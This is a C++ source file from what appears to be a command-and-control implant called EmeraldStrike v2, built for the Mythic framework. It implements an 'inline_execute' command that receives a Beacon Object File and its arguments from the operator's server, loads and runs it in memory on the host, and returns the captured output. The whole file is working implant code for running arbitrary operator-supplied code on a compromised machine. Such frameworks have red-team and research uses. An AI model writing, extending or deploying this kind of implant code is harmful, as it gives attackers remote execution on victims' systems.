// EmeraldStrike v2 — inline_execute command (src/commands/cmd_inline_execute.cc, P3 W-A)
//
// Wire (frozen; translator _CMD_SCHEMAS["inline_execute"], mirrored in
// tests/mock_mythic_server.py MOCK_CMD_SCHEMAS, packed by
// agent_functions/inline_execute.py):
//   fork_and_run_int:int32 -> bof_data:b64 -> bof_args:b64
// The agent parses IN ORDER. The translator decodes the b64 fields, so
// parser_bytes yields the raw COFF object bytes and the raw bof_pack'd
// argument blob (CS big-endian z/Z/i/s/b — the BOF consumes it through
// BeaconData*).
//
// W-A is inline-only: fork_and_run_int != 0 is rejected loudly (the
// fork-and-run BOF bootstrap is a later wave). The COFF runs on the
// tasking thread via src/bof/coff_loader.cc; BeaconOutput/BeaconPrintf
// output captured in inst->BofOutput is appended to the task response,
// and any CALLBACK_ERROR (0x0d) flags the response as an error.

#include "config.h"
#ifdef INCLUDE_CMD_INLINE_EXECUTE

#include "commands.h"
#include "common.h"
#include "../bof/bof_loader.h"

VOID cmd_inline_execute(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: fork_and_run_int -> bof_data -> bof_args.
    DWORD fork_and_run = parser_int32(args);
    DWORD bof_len = 0;
    BYTE* bof = parser_bytes(args, &bof_len);
    DWORD packed_len = 0;
    BYTE* packed = parser_bytes(args, &packed_len);

    if (fork_and_run) {
        package_add_string(inst, response,
            XSTR("fork_and_run is not implemented yet (P3 W-A is inline-only); task again without Fork & Run"));
        response->is_error = TRUE;
        return;
    }

    if (!bof || bof_len == 0) {
        package_add_string(inst, response,
            XSTR("Usage: inline_execute -BOF <bof.o> [-Arguments 'args' -ArgumentTypes '<zZisb>']"));
        response->is_error = TRUE;
        return;
    }

    // no args is legal: go(NULL, 0) — BOFs without args parse nothing
    if (!packed) packed_len = 0;

    bof_capture_reset(inst);

    DWORD rc = bof_execute_coff(inst, bof, bof_len, packed, packed_len, response);
    if (rc == 0) {
        // transfer captured BeaconOutput/BeaconPrintf bytes (multiple
        // outputs concatenate in emission order)
        if (inst->BofOutputLen > 0) {
            package_add_bytes(inst, response,
                              (const BYTE*)inst->BofOutput, inst->BofOutputLen);
        }
        if (bof_capture_had_error()) {
            response->is_error = TRUE;
        }
    }

    // free the capture buffer either way (the response holds a copy)
    bof_capture_reset(inst);
}

#endif // INCLUDE_CMD_INLINE_EXECUTE
